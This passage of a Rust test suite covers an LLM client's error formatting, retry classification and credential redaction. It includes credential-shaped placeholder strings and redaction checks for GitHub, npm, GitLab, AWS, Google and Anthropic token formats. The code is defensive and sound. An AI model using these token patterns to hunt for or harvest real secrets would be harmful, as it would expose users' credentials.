    fn a_tail_outside_a_key_is_only_cut() {
        let key = format!("-----BEGIN PRIVATE KEY-----\n{KEY_LINE}\n-----END PRIVATE KEY-----");
        assert_eq!(tail_for_redaction(&key, usize::MAX), key);
        assert_eq!(tail_for_redaction(&format!("{key} done"), 4), "done");
        // Never half a character.
        assert_eq!(tail_for_redaction("é!", 2), "!");
        // Too far back to be a key that is still open.
        let far = format!(
            "-----BEGIN PRIVATE KEY-----\n{}end",
            "line\n".repeat(MAX_KEY_LINES)
        );
        assert_eq!(tail_for_redaction(&far, 3), "end");
    }

    #[test]
    fn stops_looking_for_key_text_when_no_end_line_comes() {
        let mut redactor = LineRedactor::default();
        redactor.redact("expected -----BEGIN PRIVATE KEY-----");
        for _ in 0..MAX_KEY_LINES {
            assert_eq!(redactor.redact("ready"), "[redacted-token]");
        }
        assert_eq!(redactor.redact("ready"), "ready");
    }

    #[test]
    fn describe_returns_just_the_message_for_a_plain_error() {
        assert_eq!(describe_error(&LlmError::Config("nope".into())), "nope");
    }

    #[test]
    fn describe_appends_status_url_and_truncated_body() {
        let error = LlmError::Api(ApiError {
            message: "bad request".into(),
            status: Some(400),
            url: Some("https://api.example.com/v1/messages".into()),
            body: Some("x".repeat(600)),
            ..ApiError::default()
        });
        let out = describe_error(&error);
        assert!(out.contains("bad request"));
        assert!(out.contains("status=400"));
        assert!(out.contains("url=https://api.example.com/v1/messages"));
        assert!(out.contains(&format!("body={}", "x".repeat(500))));
        assert!(!out.contains(&"x".repeat(501)));
    }

    #[test]
    fn describe_omits_an_empty_response_body() {
        let error = LlmError::Api(ApiError {
            message: "e".into(),
            body: Some(String::new()),
            ..ApiError::default()
        });
        assert_eq!(describe_error(&error), "e");
    }

    #[test]
    fn the_kind_has_the_status_and_nothing_the_provider_said() {
        let error = LlmError::RetriesExhausted {
            attempts: 3,
            last: Box::new(LlmError::Api(ApiError {
                message: "echoed".into(),
                status: Some(500),
                body: Some("echoed".into()),
                error_type: Some("echoed".into()),
                ..ApiError::default()
            })),
        };
        assert_eq!(
            error_kind(&error),
            "the provider answered with an error (status 500)"
        );
    }

    #[test]
    fn describe_appends_the_last_attempt_as_the_cause() {
        let error = LlmError::RetriesExhausted {
            attempts: 3,
            last: Box::new(api("inner", Some(429))),
        };
        let out = describe_error(&error);
        assert!(out.starts_with("inner"), "{out}");
        assert!(out.contains("status=429"), "{out}");
        assert!(out.contains("attempts=3"), "{out}");
    }

    #[test]
    fn client_error_is_the_message_plus_status_never_the_url_or_body() {
        let error = LlmError::Api(ApiError {
            message: "model not found".into(),
            status: Some(404),
            url: Some("https://api.example.com/secret-endpoint".into()),
            body: Some("sensitive provider detail".into()),
            ..ApiError::default()
        });
        assert_eq!(client_error(&error), "model not found (status 404)");
    }

    #[test]
    fn client_error_is_just_the_message_with_no_status() {
        assert_eq!(client_error(&api("plain", None)), "plain");
    }

    #[test]
    fn error_detail_carries_status_endpoint_and_body() {
        let error = LlmError::Api(ApiError {
            message: "bad request".into(),
            status: Some(400),
            url: Some("https://litellm.internal/v1/responses".into()),
            body: Some(r#"{"error":"unsupported endpoint"}"#.into()),
            ..ApiError::default()
        });
        let out = error_detail(&error);
        assert!(out.contains("status=400"));
        assert!(out.contains("url=https://litellm.internal/v1/responses"));
        assert!(out.contains("unsupported endpoint"));
    }

    #[test]
    fn error_detail_redacts_credentials_a_provider_echoed_back() {
        let error = LlmError::Api(ApiError {
            message: "unauthorized".into(),
            body: Some("Wrong API key provided: sk-ant-abcdef0123456789abcdef.".into()),
            ..ApiError::default()
        });
        let out = error_detail(&error);
        assert!(out.contains("[redacted-token]"));
        assert!(!out.contains("abcdef0123456789"));
    }

    #[test]
    fn redacts_the_credentials_a_build_log_can_print() {
        // Built at run time, so the source holds nothing a secret scanner
        // takes for a real token.
        let body = "0123456789abcdefABCDEF";
        let secrets = [
            "https://x-access-token:s3cr3tvalue@github.com/acme/widget.git".to_string(),
            format!("gho_{body}"),
            format!("ghs_{body}"),
            format!("ghu_{body}"),
            format!("ghr_{body}"),
            format!("npm_{body}0123456789abcd"),
            format!("glpat-{}", &body[..20]),
            format!("AKIA{}", "IOSFODNN7EXAMPLE"),
            "curl -H Bearer eyJhbGciOiJIUzI1NiJ9.payload.sig".to_string(),
        ];
        for line in &secrets {
            let out = redact_secrets(line);
            assert!(out.contains("[redacted"), "{line} -> {out}");
        }
        let url = redact_secrets("fetching https://user:hunter2pass@registry.example.com/pkg");
        assert!(!url.contains("hunter2pass"), "{url}");
        assert!(
            url.contains("https://user:[redacted]@registry.example.com/pkg"),
            "{url}"
        );
        for secret in [
            "0123456789abcdefABCDEF",
            "IOSFODNN7EXAMPLE",
            "eyJhbGciOiJIUzI1NiJ9",
        ] {
            assert!(
                !secrets
                    .iter()
                    .any(|line| redact_secrets(line).contains(secret)),
                "{secret} survived"
            );
        }
        // Ordinary build output stays as it was.
        let plain = "Compiling serde v1.0.0 (https://github.com/serde-rs/serde)";
        assert_eq!(redact_secrets(plain), plain);
    }

    #[test]
    fn redacts_a_json_encoded_authorization_header() {
        let out =
            redact_secrets(r#"{"headers":{"authorization":"Bearer ya29.a0AfH6SMBxxxxxxxx"}}"#);
        assert!(!out.contains("ya29"));
        assert!(out.contains("[redacted]"));
    }

    #[test]
    fn redacts_a_credential_named_as_one_whatever_its_shape() {
        assert!(
            !redact_secrets(r#""access_token": "eyJhbGciOiJIUzI1NiJ9.payload""#).contains("eyJ")
        );
        assert!(!redact_secrets("x-api-key: 9f3c1d2e4b5a6789").contains("9f3c1d2e"));
    }

    #[test]
    fn keeps_the_endpoint_but_not_a_credential_in_its_query_string() {
        let error = LlmError::Api(ApiError {
            message: "bad request".into(),
            status: Some(400),
            url: Some(
                "https://gateway.internal/v1beta/models/x:stream?key=AIzaSyFAKEKEY123456".into(),
            ),
            ..ApiError::default()
        });
        let detail = error_detail(&error);
        assert!(detail.contains("https://gateway.internal/v1beta/models/x:stream"));
        assert!(!detail.contains("AIzaSy"));
    }

    #[test]
    fn transient_for_rate_limits_overload_and_server_errors() {
        assert!(is_transient_error(&api("slow down", Some(429))));
        assert!(is_transient_error(&api("oops", Some(503))));
        assert!(is_transient_error(&LlmError::Api(ApiError {
            message: "Overloaded".into(),
            error_type: Some("overloaded_error".into()),
            ..ApiError::default()
        })));
    }

    #[test]
    fn transient_for_a_connection_dropped_mid_stream() {
        assert!(is_transient_error(&transport(
            "terminated",
            TransportKind::Interrupted
        )));
        assert!(is_transient_error(&transport(
            "error sending request: connection reset by peer",
            TransportKind::Other
        )));
    }

    #[test]
    fn transient_looks_inside_exhausted_retries() {
        let error = LlmError::RetriesExhausted {
            attempts: 3,
            last: Box::new(api("Too Many Requests", Some(429))),
        };
        assert!(is_transient_error(&error));
    }

    #[test]
    fn transient_for_a_request_timeout_or_conflict() {
        assert!(is_transient_error(&api("timeout", Some(408))));
        assert!(is_transient_error(&api("conflict", Some(409))));
    }

    #[test]
    fn not_transient_for_a_refused_request_that_mentions_a_rate_limit() {
        assert!(!is_transient_error(&api(
            "rate limit settings invalid",
            Some(400)
        )));
    }

    #[test]
    fn not_transient_for_a_host_that_does_not_resolve_or_listen() {
        assert!(!is_transient_error(&transport(
            "dns error: failed to lookup address",
            TransportKind::Unreachable
        )));
        assert!(!is_transient_error(&transport(
            "tcp connect error: Connection refused",
            TransportKind::Unreachable
        )));
    }

    #[test]
    fn debug_output_leaves_out_the_body_and_the_url_query() {
        let error = LlmError::Api(ApiError {
            message: "bad key sk-ant-api03-abcdefghijklmnopqrstuvwxyz".into(),
            status: Some(401),
            url: Some("https://gw.example.com/v1/models?key=AIzaSecret".into()),
            body: Some("{\"echo\":\"the whole conversation\"}".into()),
            ..ApiError::default()
        });
        let debug = format!("{error:?}");
        assert!(!debug.contains("AIzaSecret"), "{debug}");
        assert!(!debug.contains("whole conversation"), "{debug}");
        assert!(!debug.contains("abcdefghijklmnop"), "{debug}");
        assert!(debug.contains("<33 bytes>"), "{debug}");
        assert!(
            debug.contains("https://gw.example.com/v1/models"),
            "{debug}"
        );
    }

    #[test]
    fn not_transient_for_a_request_the_provider_will_never_accept() {
        assert!(!is_transient_error(&api("invalid model", Some(400))));
        assert!(!is_transient_error(&api("bad key", Some(401))));
        assert!(!is_transient_error(&api("prompt is too long", None)));
    }
}
